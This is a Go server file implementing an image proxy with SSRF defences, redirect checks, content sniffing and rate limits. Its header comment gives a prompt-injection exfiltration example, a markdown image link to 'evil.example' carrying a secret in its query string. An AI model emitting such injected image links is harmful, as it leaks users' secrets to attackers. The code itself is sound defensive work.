package server

import (
	"context"
	"crypto/tls"
	"errors"
	"io"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/danielgtaylor/huma/v2"
	"go.uber.org/zap"

	"github.com/andrewmyhre/huddle/db/sqlc"
	"github.com/andrewmyhre/huddle/mcpclient"
)

// The image proxy (IMM-2933, follow-up to IMM-2932). An external image in the
// stream is drawn only after a person taps "Load image from <host>". The tap is
// the safeguard against exfiltration (a prompt-injected
// `![x](https://evil.example/?q=<secret>)` sends the secret to evil.example
// whoever fetches it); the proxy adds two things on top: the viewer's address
// is not shown to the image host, and the bytes are checked before they reach
// the browser.
//
// The fetch is an SSRF surface, so every rule is enforced here and none is
// left to the client:
//
//   - https only, no userinfo, port 443 only, a url of at most 2048 bytes.
//   - the host is resolved by the API (LookupMCPHost), every answer is checked
//     with CheckMCPAddr (the registry's check: loopback, private, link-local
//     including the metadata address, CGNAT, multicast, reserved, the cluster's
//     ranges, and IPv4-mapped, NAT64 and 6to4 forms), and the checked address is
//     the one dialled (mcpclient.SafeTransport), so a name that answers
//     differently a second time (DNS rebinding) is never asked again. The same
//     check runs on the address the socket really connects to.
//   - a redirect is followed by hand, at most 3 hops, and each hop is judged
//     by the rules above from the start.
//   - 5 seconds for the whole fetch (connect, headers and body) and 5 MiB.
//   - the bytes are sniffed, never the declared type: png, jpeg, gif, webp and
//     avif only. SVG, which can carry script, is refused like everything else.
//   - no cookie, credential or caller header is sent, and the user agent is
//     generic.
//   - the answer is nosniff, default-src 'none', private and cached for 5
//     minutes.
//
// The route is project scoped, and the session named must be one the caller
// reads (the same check as reading the session: another's answers 404).
// Tokens are refused: the route is for people tapping an image.

const (
	// ImageProxyPath is GET .../image-proxy.
	ImageProxyPath = ProjectPath + "/image-proxy"

	imageProxyMaxURL      = 2048
	imageProxyMaxBytes    = 5 << 20
	imageProxyTimeout     = 5 * time.Second
	imageProxyMaxRedirect = 3
	imageProxyUserAgent   = "Huddle-ImageProxy/1"
	// At most this many fetches run at once for one person, and in all.
	imageProxyPerUser = 4
	imageProxyGlobal  = 16
	// imageProxyBurst and imageProxyEvery: a person's bucket holds 30 fetches
	// and gains one every 2 seconds.
	imageProxyBurst = 30
	imageProxyEvery = 2 * time.Second
)

// imageProxySessions is how the proxy asks whether the caller reads a session.
// *SessionAPI answers it.
type imageProxySessions interface {
	session(ctx context.Context, project, id string) (sqlc.Session, error)
}

// ImageProxyOptions are the seams of the proxy. The zero value is production.
type ImageProxyOptions struct {
	// Check refuses an address; nil is CheckMCPAddr.
	Check func(netip.Addr) error
	// Lookup resolves a host; nil is LookupMCPHost.
	Lookup func(ctx context.Context, host string) ([]netip.Addr, error)
	// TLS is the client's TLS config; tests trust their own server.
	TLS *tls.Config
	// AnyPort admits ports other than 443. Only tests set it.
	AnyPort bool
	// Now is the clock of the rate limit; nil is time.Now.
	Now func() time.Time
}

// ImageProxyAPI serves GET .../image-proxy.
type ImageProxyAPI struct {
	sessions imageProxySessions
	hc       *http.Client
	anyPort  bool
	timeout  time.Duration
	log      *zap.Logger
	limit    *tokenBuckets
	// gate bounds the fetches in flight, per person and in all.
	gate *fetchGate
}

// NewImageProxyAPI returns the proxy. A nil log is a no-op logger.
func NewImageProxyAPI(sessions imageProxySessions, log *zap.Logger, o ImageProxyOptions) *ImageProxyAPI {
	if log == nil {
		log = zap.NewNop()
	}
	check, lookup := o.Check, o.Lookup
	if check == nil {
		check = CheckMCPAddr
	}
	if lookup == nil {
		lookup = LookupMCPHost
	}
	tr := mcpclient.SafeTransport(mcpclient.Options{CheckAddr: check, LookupHost: lookup, DialTimeout: imageProxyTimeout, CallTimeout: imageProxyTimeout})
	tr.TLSClientConfig = o.TLS
	tr.DisableKeepAlives = true
	tr.DisableCompression = true
	now := o.Now
	if now == nil {
		now = time.Now
	}
	return &ImageProxyAPI{
		sessions: sessions, anyPort: o.AnyPort, timeout: imageProxyTimeout, log: log.With(zap.String("scope", "image_proxy")),
		// No Jar: no cookie is stored or sent. Redirects are followed by hand.
		hc:    &http.Client{Transport: tr, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }},
		limit: newTokenBuckets(imageProxyBurst, imageProxyEvery, now),
		gate:  &fetchGate{perUser: imageProxyPerUser, global: imageProxyGlobal, users: map[string]int{}},
	}
}

// NewImageProxy returns the image proxy over this API's sessions.
func (a *SessionAPI) NewImageProxy() *ImageProxyAPI {
	return NewImageProxyAPI(a, a.log, ImageProxyOptions{})
}

// ImageProxyInput is the request of GET .../image-proxy.
type ImageProxyInput struct {
	ProjectID string `path:"projectID" doc:"The project's id or its slug."`
	SessionID string `query:"session_id" format:"uuid" doc:"The session whose stream shows the image. The caller must read it."`
	URL       string `query:"url" minLength:"1" maxLength:"2048" doc:"The image's address: https, no credentials, port 443."`
}

// Fetch is GET .../image-proxy.
func (a *ImageProxyAPI) Fetch(ctx context.Context, in *ImageProxyInput) (*huma.StreamResponse, error) {
	if err := refuseToken(ctx, "load an external image"); err != nil {
		return nil, err
	}
	actor, ok := actorFromContext(ctx)
	if !ok {
		return nil, huma.Error401Unauthorized("sign in to load an image")
	}
	row, err := a.sessions.session(ctx, in.ProjectID, in.SessionID)
	if err != nil {
		return nil, err
	}
	first, err := a.parse(in.URL)
	if err != nil {
		return nil, err
	}
	// Fetches in flight are bounded too, so a held upstream cannot pin the
	// API's connections: over the cap is a 429 at once, never a wait.
	if !a.gate.enter(actor) {
		return nil, huma.ErrorWithHeaders(huma.Error429TooManyRequests("too many images are loading; try again shortly"), http.Header{"Retry-After": {retryAfterValue(time.Second)}})
	}
	defer a.gate.leave(actor)
	if wait := a.limit.take(actor); wait > 0 {
		return nil, huma.ErrorWithHeaders(huma.Error429TooManyRequests("too many images loaded; try again shortly"), http.Header{"Retry-After": {retryAfterValue(wait)}})
	}
	// The audit names who, which session and which host: never the query
	// string or the path, which is where a leaked secret would be.
	audit := func(outcome string, status int) {
		a.log.Info("image proxy fetch", zap.String("request_id", RequestIDFromContext(ctx)), zap.String("user", actor),
			zap.String("session", uuidString(row.ID)), zap.String("host", first.Hostname()), zap.String("outcome", outcome), zap.Int("status", status))
	}
	data, mediaType, ferr := a.fetch(ctx, first)
	if ferr != nil {
		audit(ferr.outcome, ferr.status)
		return nil, huma.NewError(ferr.status, ferr.detail)
	}
	audit("ok", http.StatusOK)
	return &huma.StreamResponse{Body: func(hctx huma.Context) {
		hctx.SetHeader("Content-Type", mediaType)
		hctx.SetHeader("Content-Length", strconv.Itoa(len(data)))
		hctx.SetHeader("Content-Security-Policy", "default-src 'none'")
		hctx.SetHeader("X-Content-Type-Options", "nosniff")
		hctx.SetHeader("Cache-Control", "private, max-age=300")
		hctx.SetStatus(http.StatusOK)
		_, _ = hctx.BodyWriter().Write(data)
	}}, nil
}

// imageFetchError is why a fetch failed: the status and words the caller
// sees (never a resolved address, a hop's url or the host's own answer) and
// the outcome the audit line records.
type imageFetchError struct {
	status  int
	detail  string
	outcome string
}

var errImageUnreachable = imageFetchError{http.StatusBadGateway, "the image could not be fetched", "unreachable"}

// parse checks the shape of an address: https, a host, no credentials, port
// 443 (a test may open others), at most 2048 bytes, no fragment.
func (a *ImageProxyAPI) parse(raw string) (*url.URL, error) {
	bad := func(why string) error {
		return huma.Error422UnprocessableEntity("the image address is not allowed: " + why)
	}
	if raw == "" || len(raw) > imageProxyMaxURL || strings.TrimSpace(raw) != raw || strings.ContainsAny(raw, "\x00\r\n\t \\") {
		return nil, bad("it is not a plain address")
	}
	u, err := url.Parse(raw)
	if err != nil {
		return nil, bad("it is not a plain address")
	}
	if u.Scheme != "https" {
		return nil, bad("only https images are loaded")
	}
	if u.User != nil {
		return nil, bad("it names credentials")
	}
	if u.Hostname() == "" || u.Opaque != "" {
		return nil, bad("it names no host")
	}
	if p := u.Port(); p != "" && p != "443" && !a.anyPort {
		return nil, bad("only port 443 is used")
	}
	u.Fragment = ""
	return u, nil
}

// fetch gets u, following at most imageProxyMaxRedirect redirects by hand, each
// one judged by parse and by the transport's address checks like the first.
func (a *ImageProxyAPI) fetch(ctx context.Context, u *url.URL) ([]byte, string, *imageFetchError) {
	ctx, cancel := context.WithTimeout(ctx, a.timeout)
	defer cancel()
	for hop := 0; ; hop++ {
		// Nothing of the caller's is forwarded: only these.
		req := (&http.Request{Method: http.MethodGet, URL: u, Host: u.Host, Header: http.Header{
			"User-Agent": {imageProxyUserAgent},
			"Accept":     {"image/png,image/jpeg,image/gif,image/webp,image/avif"},
		}}).WithContext(ctx)
		res, err := a.hc.Do(req)
		if err != nil {
			return nil, "", a.transportError(ctx, err)
		}
		switch res.StatusCode {
		case http.StatusMovedPermanently, http.StatusFound, http.StatusSeeOther, http.StatusTemporaryRedirect, http.StatusPermanentRedirect:
			loc := res.Header.Get("Location")
			_ = res.Body.Close()
			if hop >= imageProxyMaxRedirect {
				return nil, "", &imageFetchError{http.StatusBadGateway, "the image redirected too many times", "too_many_redirects"}
			}
			next, err := u.Parse(loc)
			if loc == "" || err != nil {
				return nil, "", &errImageUnreachable
			}
			checked, perr := a.parse(next.String())
			if perr != nil {
				return nil, "", &imageFetchError{http.StatusBadGateway, "the image redirected somewhere that is not allowed", "refused_redirect"}
			}
			u = checked
			continue
		case http.StatusOK:
		default:
			_ = res.Body.Close()
			return nil, "", &imageFetchError{http.StatusBadGateway, "the image host answered " + strconv.Itoa(res.StatusCode), "upstream_status"}
		}
		defer res.Body.Close()
		if res.ContentLength > imageProxyMaxBytes {
			return nil, "", &imageFetchError{http.StatusRequestEntityTooLarge, "the image is over 5 MiB", "too_large"}
		}
		data, err := io.ReadAll(io.LimitReader(res.Body, imageProxyMaxBytes+1))
		if err != nil {
			return nil, "", a.transportError(ctx, err)
		}
		if len(data) > imageProxyMaxBytes {
			return nil, "", &imageFetchError{http.StatusRequestEntityTooLarge, "the image is over 5 MiB", "too_large"}
		}
		mt := sniffImage(data)
		if mt == "" {
			return nil, "", &imageFetchError{http.StatusUnsupportedMediaType, "the address is not a PNG, JPEG, GIF, WebP or AVIF image", "wrong_type"}
		}
		return data, mt, nil
	}
}

// transportError maps a failed request. A refused address and an
// unresolvable host read the same to the caller, so the route is no probe of
// the cluster's names; the audit line tells them apart.
func (a *ImageProxyAPI) transportError(ctx context.Context, err error) *imageFetchError {
	switch {
	case errors.Is(ctx.Err(), context.DeadlineExceeded):
		return &imageFetchError{http.StatusGatewayTimeout, "the image host took too long", "timeout"}
	case errors.Is(err, mcpclient.ErrForbiddenAddr):
		return &imageFetchError{http.StatusBadGateway, errImageUnreachable.detail, "refused_address"}
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return &imageFetchError{http.StatusGatewayTimeout, "the image host took too long", "timeout"}
	}
	return &errImageUnreachable
}

// sniffImage is the media type of data decided from its bytes, or "" for
// anything that is not a PNG, JPEG, GIF, WebP or AVIF image (SVG included:
// DetectContentType calls it text). The declared type is never consulted.
func sniffImage(data []byte) string {
	switch mt := http.DetectContentType(data); mt {
	case "image/png", "image/jpeg", "image/gif", "image/webp":
		return mt
	}
	// AVIF: an ISO box "ftyp" whose major brand is avif or avis.
	if len(data) >= 12 && string(data[4:8]) == "ftyp" && (string(data[8:12]) == "avif" || string(data[8:12]) == "avis") {
		return "image/avif"
	}
	return ""
}

// tokenBuckets is a per-key token bucket: each key may burst up to size
// takes and gains one every interval. Idle full buckets are dropped.
type tokenBuckets struct {
	mu       sync.Mutex
	size     float64
	interval time.Duration
	now      func() time.Time
	m        map[string]*bucket
	swept    time.Time
}

type bucket struct {
	tokens float64
	at     time.Time
}

func newTokenBuckets(size int, interval time.Duration, now func() time.Time) *tokenBuckets {
	return &tokenBuckets{size: float64(size), interval: interval, now: now, m: map[string]*bucket{}}
}

// take spends one token of key and returns 0, or returns how long until one
// is available.
func (t *tokenBuckets) take(key string) time.Duration {
	t.mu.Lock()
	defer t.mu.Unlock()
	now := t.now()
	if now.Sub(t.swept) > time.Minute {
		t.swept = now
		for k, b := range t.m {
			if b.tokens+float64(now.Sub(b.at))/float64(t.interval) >= t.size {
				delete(t.m, k)
			}
		}
	}
	b := t.m[key]
	if b == nil {
		b = &bucket{tokens: t.size, at: now}
		t.m[key] = b
	}
	b.tokens += float64(now.Sub(b.at)) / float64(t.interval)
	if b.tokens > t.size {
		b.tokens = t.size
	}
	b.at = now
	if b.tokens < 1 {
		return time.Duration((1 - b.tokens) * float64(t.interval))
	}
	b.tokens--
	return 0
}

// fetchGate counts the fetches in flight, per key and in all.
type fetchGate struct {
	mu      sync.Mutex
	perUser int
	global  int
	total   int
	users   map[string]int
}

// enter takes a place for key, or reports that none is free.
func (g *fetchGate) enter(key string) bool {
	g.mu.Lock()
	defer g.mu.Unlock()
	if g.total >= g.global || g.users[key] >= g.perUser {
		return false
	}
	g.total++
	g.users[key]++
	return true
}

// leave gives key's place back.
func (g *fetchGate) leave(key string) {
	g.mu.Lock()
	defer g.mu.Unlock()
	g.total--
	if g.users[key]--; g.users[key] <= 0 {
		delete(g.users, key)
	}
}
